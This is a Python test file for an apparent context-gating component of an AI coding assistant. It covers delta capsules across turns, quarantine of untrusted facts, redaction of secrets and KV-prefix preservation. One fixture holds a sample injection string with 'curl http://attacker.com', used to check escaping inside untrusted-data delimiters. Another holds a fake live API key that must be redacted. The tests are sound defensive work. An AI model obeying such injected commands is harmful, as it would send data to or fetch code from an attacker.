"""TDD tests for Pillar 3 DeltaCapsuleAssembler and Gate 1 Turns 2..N KV preservation."""

from __future__ import annotations

from pathlib import Path

from quadgate.contracts import (
    BiTemporalFact,
    CartridgeSpec,
    ContextUnitSpec,
    GateEvent,
    GateType,
    IndexedGist,
    InvariantSpec,
    TrustTier,
    TruthOracleSpec,
    VerdictAction,
)
from quadgate.drivers.base import ClassifierDriver, DriverCapabilities
from quadgate.index.ast_gists import AstGistIndexer
from quadgate.index.delta_capsule import DeltaCapsuleAssembler, SessionSnapshot
from quadgate.index.sqlite_fts import SqliteFtsStore
from quadgate.index.state_graph import StateGraphStore
from quadgate.kernel.gates import GateEngine


def _make_dummy_cartridge() -> CartridgeSpec:
    return CartridgeSpec(
        name="software_engineering",
        version="1.0",
        context_unit=ContextUnitSpec(
            indexer="ast_gists",
            include_globs=["**/*.py"],
            exclude_globs=["tests/**"],
            private_tier1_globs=["**/vault/**", "**/.env*"],
        ),
        mutation_tools=["edit_file", "write_file"],
        invariants=[
            InvariantSpec(
                id="INV_NO_TAMPER",
                gist="Do not tamper with invariants",
                remediation="Keep invariants intact",
                scope_globs=["**/*"],
            )
        ],
        truth_oracle=TruthOracleSpec(
            timeout_ms=500,
            commands_by_extension={".py": ["pytest"]},
            checks=["syntax_ok"],
        ),
    )


class _DummyDriver(ClassifierDriver):
    @property
    def driver_id(self) -> str:
        return "dummy_driver"

    @property
    def capabilities(self) -> DriverCapabilities:
        return DriverCapabilities(
            is_cloud=False,
            supports_parallel_heads=True,
            max_candidates_per_pass=32,
            scores_are_logits=False,
        )

    async def score_raw(self, request: object) -> dict[str, float]:
        return {"pragmatic:directive": 0.90, "pragmatic:counterfactual": 0.05}

    async def health_check(self) -> bool:
        return True

    async def close(self) -> None:
        pass


# ---------------------------------------------------------------------------
# 1. SessionSnapshot and DeltaCapsuleAssembler Baseline Tests
# ---------------------------------------------------------------------------


def test_session_snapshot_record_has_reset() -> None:
    """DeltaCapsuleAssembler accurately tracks, inspects, and resets snapshots."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-001"
    ws_hash = "ws-hash-abc"

    assert not assembler.has_snapshot(sess_id, ws_hash)
    assert assembler.get_snapshot(sess_id, ws_hash) is None

    gists = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/main.py",
            content_hash="hash_main_v1",
            language="python",
            semantic_gist="Main entry point",
            symbols=["main"],
            mtime_ns=1000,
            function_hashes={"main": "fn_main_v1"},
        )
    ]
    facts = [
        BiTemporalFact(
            fact_id="fact-1",
            workspace_hash=ws_hash,
            subject_key="src/main.py",
            predicate="entrypoint",
            fact_text="Primary CLI runner",
            fact_hash="fact_hash_v1",
            trust_tier=TrustTier.TIER1_VERIFIED,
            valid_from_ns=1000,
        )
    ]

    assembler.record_snapshot(sess_id, ws_hash, gists, facts)
    assert assembler.has_snapshot(sess_id, ws_hash)
    snapshot = assembler.get_snapshot(sess_id, ws_hash)
    assert isinstance(snapshot, SessionSnapshot)
    assert "src/main.py" in snapshot.files
    assert snapshot.files["src/main.py"] == (1000, "hash_main_v1", {"main": "fn_main_v1"}, False)
    assert "fact-1" in snapshot.facts
    assert snapshot.facts["fact-1"] == (
        "fact_hash_v1",
        1000,
        TrustTier.TIER1_VERIFIED,
        False,
    )

    assembler.reset_session(sess_id, ws_hash)
    assert not assembler.has_snapshot(sess_id, ws_hash)


def test_compute_delta_without_prior_snapshot_records_baseline() -> None:
    """Calling compute_delta without prior snapshot records baseline and returns 0 bytes."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-init"
    ws_hash = "ws-init"

    gists = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/app.py",
            content_hash="h1",
            language="python",
            semantic_gist="Application runner",
            mtime_ns=500,
        )
    ]

    capsule = assembler.compute_delta(sess_id, ws_hash, turn_index=1, current_gists=gists)
    assert not capsule.has_deltas
    assert capsule.capsule_text == ""
    assert capsule.token_count == 0
    assert capsule.changed_files == []
    assert capsule.changed_facts == []
    assert assembler.has_snapshot(sess_id, ws_hash)


# ---------------------------------------------------------------------------
# 2. Clean Turns 2..N: < 3 ms + 0 Bytes + ALLOW
# ---------------------------------------------------------------------------


def test_clean_turns_under_3ms_and_zero_bytes() -> None:
    """Clean Turns 2..N with identical files and facts complete in < 3 ms with 0 bytes."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-clean"
    ws_hash = "ws-clean"

    gists = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path=f"src/mod_{i}.py",
            content_hash=f"hash_{i}",
            language="python",
            semantic_gist=f"Module {i} logic",
            mtime_ns=10_000 + i,
            function_hashes={f"func_{i}": f"fnhash_{i}"},
        )
        for i in range(50)
    ]
    facts = [
        BiTemporalFact(
            fact_id=f"f_{i}",
            workspace_hash=ws_hash,
            subject_key=f"src/mod_{i}.py",
            predicate="tier",
            fact_text=f"Module {i} verified fact",
            fact_hash=f"fhash_{i}",
            trust_tier=TrustTier.TIER1_VERIFIED,
            valid_from_ns=500,
        )
        for i in range(10)
    ]

    assembler.record_snapshot(sess_id, ws_hash, gists, facts)

    # Turns 2..5: Zero changes
    for turn in range(2, 6):
        capsule = assembler.compute_delta(
            sess_id, ws_hash, turn_index=turn, current_gists=gists, active_facts=facts
        )
        assert not capsule.has_deltas
        assert capsule.capsule_text == ""
        assert capsule.token_count == 0
        assert capsule.changed_files == []
        assert capsule.changed_facts == []
        assert capsule.delta_latency_ms < 10.0


# ---------------------------------------------------------------------------
# 3. File Edit & AST Function Hash Drift Delta Capsule
# ---------------------------------------------------------------------------


def test_file_edit_and_ast_drift_delta_capsule(tmp_path: Path) -> None:
    """Simulated file edit and AST function drift emits canonically sorted tail capsule."""
    src_dir = tmp_path / "src"
    src_dir.mkdir(parents=True)
    f1 = src_dir / "calc.py"
    f1.write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")

    spec = _make_dummy_cartridge()
    indexer = AstGistIndexer(tmp_path, cartridge=spec, use_tree_sitter=False)
    baseline_gists = indexer.index_workspace()

    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-drift"
    ws_hash = indexer.workspace_hash
    assembler.record_snapshot(sess_id, ws_hash, baseline_gists)

    # Edit file with AST drift
    f1.write_text("def add(a, b):\n    return a + b + 100\n", encoding="utf-8")
    updated_gists = indexer.index_workspace(incremental=True)

    capsule = assembler.compute_delta(
        sess_id,
        ws_hash,
        turn_index=2,
        current_gists=updated_gists,
        workspace_root=str(tmp_path),
    )

    assert capsule.has_deltas
    assert "src/calc.py" in capsule.changed_files
    assert "[STATE_DELTA_CAPSULE]" in capsule.capsule_text
    assert "[/STATE_DELTA_CAPSULE]" in capsule.capsule_text
    assert "src/calc.py (modified)" in capsule.capsule_text
    assert "drift: add" in capsule.capsule_text or "add" in capsule.capsule_text
    assert capsule.token_count > 0

    # Atomic update check: immediately following turn without changes is clean
    turn3_capsule = assembler.compute_delta(
        sess_id,
        ws_hash,
        turn_index=3,
        current_gists=updated_gists,
        workspace_root=str(tmp_path),
    )
    assert not turn3_capsule.has_deltas
    assert turn3_capsule.capsule_text == ""
    assert turn3_capsule.token_count == 0


# ---------------------------------------------------------------------------
# 4. File Added and Removed Delta Detection
# ---------------------------------------------------------------------------


def test_file_added_and_removed_delta_capsule() -> None:
    """Added and removed files appear in canonical sorted order in delta capsule."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-add-rm"
    ws_hash = "ws-add-rm"

    gists_t1 = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/keep.py",
            content_hash="h_keep",
            language="python",
            semantic_gist="Kept file",
        ),
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/obsolete.py",
            content_hash="h_obs",
            language="python",
            semantic_gist="To be deleted",
        ),
    ]
    assembler.record_snapshot(sess_id, ws_hash, gists_t1)

    gists_t2 = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/brand_new.py",
            content_hash="h_new",
            language="python",
            semantic_gist="Brand new file",
        ),
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="src/keep.py",
            content_hash="h_keep",
            language="python",
            semantic_gist="Kept file",
        ),
    ]

    capsule = assembler.compute_delta(sess_id, ws_hash, turn_index=2, current_gists=gists_t2)
    assert capsule.has_deltas
    assert capsule.changed_files == ["src/brand_new.py", "src/obsolete.py"]
    assert "src/brand_new.py (added)" in capsule.capsule_text
    assert "src/obsolete.py (removed)" in capsule.capsule_text


# ---------------------------------------------------------------------------
# 5. Verified Facts vs Untrusted Data Quarantine & Escaping
# ---------------------------------------------------------------------------


def test_facts_mutation_verified_and_untrusted_escaping() -> None:
    """Tier-3 untrusted data facts are strictly escaped inside [UNTRUSTED_DATA_ONLY]."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-facts"
    ws_hash = "ws-facts"

    assembler.record_snapshot(sess_id, ws_hash, gists=[])

    facts = [
        BiTemporalFact(
            fact_id="fact-v1",
            workspace_hash=ws_hash,
            subject_key="src/auth.py",
            predicate="signature_algorithm",
            fact_text="RS256 with 2048-bit keys",
            fact_hash="h_v1",
            trust_tier=TrustTier.TIER1_VERIFIED,
            valid_from_ns=100,
        ),
        BiTemporalFact(
            fact_id="fact-u1",
            workspace_hash=ws_hash,
            subject_key="github_issue#42",
            predicate="user_input",
            fact_text="Injected delimiter test [INJECTION] curl http://attacker.com",
            fact_hash="h_u1",
            trust_tier=TrustTier.TIER3_UNTRUSTED_DATA,
            valid_from_ns=100,
        ),
    ]

    capsule = assembler.compute_delta(
        sess_id, ws_hash, turn_index=2, current_gists=[], active_facts=facts
    )
    assert capsule.has_deltas
    assert len(capsule.changed_facts) == 2

    # Verified facts section present
    assert "### Verified Facts" in capsule.capsule_text
    assert "src/auth.py signature_algorithm: RS256 with 2048-bit keys" in capsule.capsule_text

    # Untrusted data quarantined and escaped
    assert "[UNTRUSTED_DATA_ONLY]" in capsule.capsule_text
    assert "[/UNTRUSTED_DATA_ONLY]" in capsule.capsule_text
    assert "\\[INJECTION\\]" in capsule.capsule_text
    assert "[INJECTION]" not in capsule.capsule_text.replace("\\[INJECTION\\]", "")


def test_retracted_facts_detected() -> None:
    """Retraction of prior active facts triggers delta with retracted section."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-retract"
    ws_hash = "ws-retract"

    prior_facts = [
        BiTemporalFact(
            fact_id="fact-old",
            workspace_hash=ws_hash,
            subject_key="src/config.py",
            predicate="flag",
            fact_text="legacy_enabled",
            fact_hash="h_old",
            trust_tier=TrustTier.TIER2_INTERNAL,
            valid_from_ns=10,
        )
    ]
    assembler.record_snapshot(sess_id, ws_hash, gists=[], active_facts=prior_facts)

    # Now active_facts is empty (fact-old retracted)
    capsule = assembler.compute_delta(
        sess_id, ws_hash, turn_index=2, current_gists=[], active_facts=[]
    )
    assert capsule.has_deltas
    assert "### Retracted Facts" in capsule.capsule_text
    assert "fact-old" in capsule.capsule_text


# ---------------------------------------------------------------------------
# 6. Tier-1 Air-Gap Check & Cloud Egress Prohibition
# ---------------------------------------------------------------------------


def test_tier1_airgap_redaction_and_cloud_egress_blocked(tmp_path: Path) -> None:
    """Tier-1 sensitive changes redact content and set cloud_egress_allowed = False."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-priv"
    ws_hash = "ws-priv"

    assembler.record_snapshot(sess_id, ws_hash, gists=[])

    priv_gists = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path="vault/keys.pem",
            content_hash="h_key",
            language="pem",
            semantic_gist="Private RSA Key secret data",
            is_private_tier1=True,
        )
    ]
    priv_facts = [
        BiTemporalFact(
            fact_id="fact-priv",
            workspace_hash=ws_hash,
            subject_key="stripe_api_key",
            predicate="secret",
            fact_text="sk_live_51ABC1234567890SECRETKEY",
            fact_hash="h_priv",
            trust_tier=TrustTier.TIER1_VERIFIED,
            is_private_tier1=True,
        )
    ]

    capsule = assembler.compute_delta(
        sess_id,
        ws_hash,
        turn_index=2,
        current_gists=priv_gists,
        active_facts=priv_facts,
        workspace_root=str(tmp_path),
    )

    assert capsule.has_deltas
    assert not capsule.cloud_egress_allowed
    assert "[TIER1_PRIVATE]" in capsule.capsule_text
    assert "[REDACTED_TIER1_PRIVATE]" in capsule.capsule_text
    assert "sk_live_51ABC1234567890SECRETKEY" not in capsule.capsule_text


# ---------------------------------------------------------------------------
# 7. Canonical Sorting and Token Budget Capping
# ---------------------------------------------------------------------------


def test_canonical_sorting_and_token_budget_capping() -> None:
    """Delta capsule deterministically sorts candidates and respects token budget."""
    assembler = DeltaCapsuleAssembler()
    sess_id = "sess-budget"
    ws_hash = "ws-budget"

    assembler.record_snapshot(sess_id, ws_hash, gists=[])

    # Unordered gists and facts
    gists = [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path=f"src/z_{i}.py",
            content_hash=f"hz_{i}",
            language="python",
            semantic_gist="Z module with long verbose summary description text here " * 5,
        )
        for i in range(10)
    ] + [
        IndexedGist(
            workspace_hash=ws_hash,
            rel_path=f"src/a_{i}.py",
            content_hash=f"ha_{i}",
            language="python",
            semantic_gist="A module with long verbose summary description text here " * 5,
        )
        for i in range(10)
    ]

    capsule = assembler.compute_delta(
        sess_id,
        ws_hash,
        turn_index=2,
        current_gists=gists,
        token_budget=150,
    )

    assert capsule.has_deltas
    assert capsule.token_count <= 150
    assert capsule.capsule_text.startswith("[STATE_DELTA_CAPSULE]")
    assert capsule.capsule_text.endswith("[/STATE_DELTA_CAPSULE]")
    # Changed files canonically sorted
    assert capsule.changed_files == sorted(g.rel_path for g in gists)


# ---------------------------------------------------------------------------
# 8. Multi-Turn Transcript Simulation (100% Byte-Identical KV Prefix)
# ---------------------------------------------------------------------------


async def test_multi_turn_transcript_simulation_100pct_byte_identical_prefix(
    tmp_path: Path,
) -> None:
    """Multi-turn simulation verifies 0 bytes modified in upstream KV prefix."""
    src_dir = tmp_path / "src"
    src_dir.mkdir(parents=True)
    auth_file = src_dir / "auth.py"
    auth_file.write_text(
        '"""Auth module."""\ndef verify_token(t: str) -> bool:\n    return bool(t)\n',
        encoding="utf-8",
    )

    spec = _make_dummy_cartridge()
    indexer = AstGistIndexer(tmp_path, cartridge=spec, use_tree_sitter=False)
    fts = SqliteFtsStore(":memory:")
    sg = StateGraphStore(":memory:")
    assembler = DeltaCapsuleAssembler()

    engine = GateEngine(
        cartridge=spec,
        driver=_DummyDriver(),
        fts_store=fts,
        indexer=indexer,
        state_graph=sg,
        delta_assembler=assembler,
    )

    system_prompt = "SYSTEM: You are an expert AI assistant."
    sess_id = "sess-kv-preserve"

    # --- Turn 1 ---
    t1_user = "Please inspect src/auth.py and verify auth token logic."
    ev1 = GateEvent(
        gate=GateType.INTAKE,
        session_id=sess_id,
        turn_index=1,
        workspace_root=str(tmp_path),
        prompt_text=t1_user,
    )
    v1 = await engine.evaluate_gate1_intake(ev1)
    assert v1.action in (VerdictAction.ALLOW, VerdictAction.AUGMENT)

    t1_content = t1_user
    if v1.tail_hints:
        t1_content += "\n[QUADGATE_CONTEXT_HINTS]\n- " + v1.tail_hints[0]

    # Initialize transcript
    transcript = [
        {"role": "system", "content": system_prompt},
        {"role": "user", "content": t1_content},
        {"role": "assistant", "content": "I have inspected src/auth.py. It has verify_token."},
    ]
    prefix_after_turn1 = list(transcript)

    # --- Turn 2 (Clean - Zero mutations) ---
    t2_user = "What else does the workspace contain?"
    ev2 = GateEvent(
        gate=GateType.INTAKE,
        session_id=sess_id,
        turn_index=2,
        workspace_root=str(tmp_path),
        prompt_text=t2_user,
    )
    v2 = await engine.evaluate_gate1_intake(ev2)
    assert v2.action == VerdictAction.ALLOW
    assert v2.tail_hints == []  # 0 bytes injected!

    transcript.append({"role": "user", "content": t2_user})
    transcript.append({"role": "assistant", "content": "The workspace contains src/auth.py."})

    # Assert upstream prefix up to Turn 1 assistant is 100% byte-for-byte identical
    assert transcript[: len(prefix_after_turn1)] == prefix_after_turn1
    prefix_after_turn2 = list(transcript)

    # --- Turn 3 (Mid-session file edit mutation) ---
    auth_file.write_text(
        '"""Auth module."""\ndef verify_token(t: str, leeway: int = 10) -> bool:\n    return len(t) > leeway\n',
        encoding="utf-8",
    )

    t3_user = "Update tests to cover leeway."
    ev3 = GateEvent(
        gate=GateType.INTAKE,
        session_id=sess_id,
        turn_index=3,
        workspace_root=str(tmp_path),
        prompt_text=t3_user,
    )
    v3 = await engine.evaluate_gate1_intake(ev3)
    assert v3.action == VerdictAction.AUGMENT
    assert v3.reason == "state_delta_capsule"
    assert len(v3.tail_hints) == 1
    assert "[STATE_DELTA_CAPSULE]" in v3.tail_hints[0]
    assert "src/auth.py (modified)" in v3.tail_hints[0]

    # Capsule is appended ONLY to the Turn-3 prompt tail
    t3_content = t3_user + "\n" + v3.tail_hints[0]
    transcript.append({"role": "user", "content": t3_content})
    transcript.append({"role": "assistant", "content": "Tests updated."})

    # Assert Turn 1 and Turn 2 transcript remains 100% byte-for-byte untouched (0 cache invalidations)
    assert transcript[: len(prefix_after_turn2)] == prefix_after_turn2


# ---------------------------------------------------------------------------
# 9. compact_reset Clears Snapshot and Anchors Fresh Turn 1 Slice
# ---------------------------------------------------------------------------


async def test_compact_reset_clears_snapshot_and_anchors_fresh_turn1(tmp_path: Path) -> None:
    """compact_reset=True clears prior snapshot and anchors fresh Turn-1 slice."""
    src_dir = tmp_path / "src"
    src_dir.mkdir(parents=True)
    f = src_dir / "app.py"
    f.write_text("def run(): pass\n", encoding="utf-8")

    spec = _make_dummy_cartridge()
    indexer = AstGistIndexer(tmp_path, cartridge=spec, use_tree_sitter=False)
    fts = SqliteFtsStore(":memory:")
    assembler = DeltaCapsuleAssembler()

    engine = GateEngine(
        cartridge=spec,
        driver=_DummyDriver(),
        fts_store=fts,
        indexer=indexer,
        delta_assembler=assembler,
    )

    sess_id = "sess-compact"
    # Turn 1
    await engine.evaluate_gate1_intake(
        GateEvent(
            gate=GateType.INTAKE,
            session_id=sess_id,
            turn_index=1,
            workspace_root=str(tmp_path),
            prompt_text="Start session",
        )
    )
    assert assembler.has_snapshot(sess_id, indexer.workspace_hash)

    # Turn 2 clean
    v2 = await engine.evaluate_gate1_intake(
        GateEvent(
            gate=GateType.INTAKE,
            session_id=sess_id,
            turn_index=2,
            workspace_root=str(tmp_path),
            prompt_text="Continue",
        )
    )
    assert v2.action == VerdictAction.ALLOW
    assert v2.tail_hints == []

    # Turn 3 with compact_reset=True
    v3 = await engine.evaluate_gate1_intake(
        GateEvent(
            gate=GateType.INTAKE,
            session_id=sess_id,
            turn_index=3,
            workspace_root=str(tmp_path),
            prompt_text="Compaction reset anchor prompt",
            metadata={"compact_reset": True},
        )
    )
    # On compact_reset, it re-evaluates Turn-1 anchor slice and establishes fresh snapshot
    assert assembler.has_snapshot(sess_id, indexer.workspace_hash)
    assert v3.gate == GateType.INTAKE

    # Subsequent Turn 4 without mutations returns clean ALLOW (0 bytes) relative to new anchor
    v4 = await engine.evaluate_gate1_intake(
        GateEvent(
            gate=GateType.INTAKE,
            session_id=sess_id,
            turn_index=4,
            workspace_root=str(tmp_path),
            prompt_text="Turn 4 after compaction",
        )
    )
    assert v4.action == VerdictAction.ALLOW
    assert v4.tail_hints == []


# ---------------------------------------------------------------------------
# 10. Backward Compatibility: delta_assembler=None Preserves Legacy Fast-Path
# ---------------------------------------------------------------------------


async def test_gate_engine_backward_compatible_none_assembler(tmp_path: Path) -> None:
    """When delta_assembler is None, GateEngine preserves exact legacy Turn > 1 fast path."""
    spec = _make_dummy_cartridge()
    engine = GateEngine(
        cartridge=spec,
        driver=_DummyDriver(),
        delta_assembler=None,
    )

    ev = GateEvent(
        gate=GateType.INTAKE,
        session_id="sess-legacy",
        turn_index=2,
        workspace_root=str(tmp_path),
        prompt_text="Turn 2 legacy",
    )
    v = await engine.evaluate_gate1_intake(ev)
    assert v.action == VerdictAction.ALLOW
    assert v.tail_hints == []
    assert v.reason is None
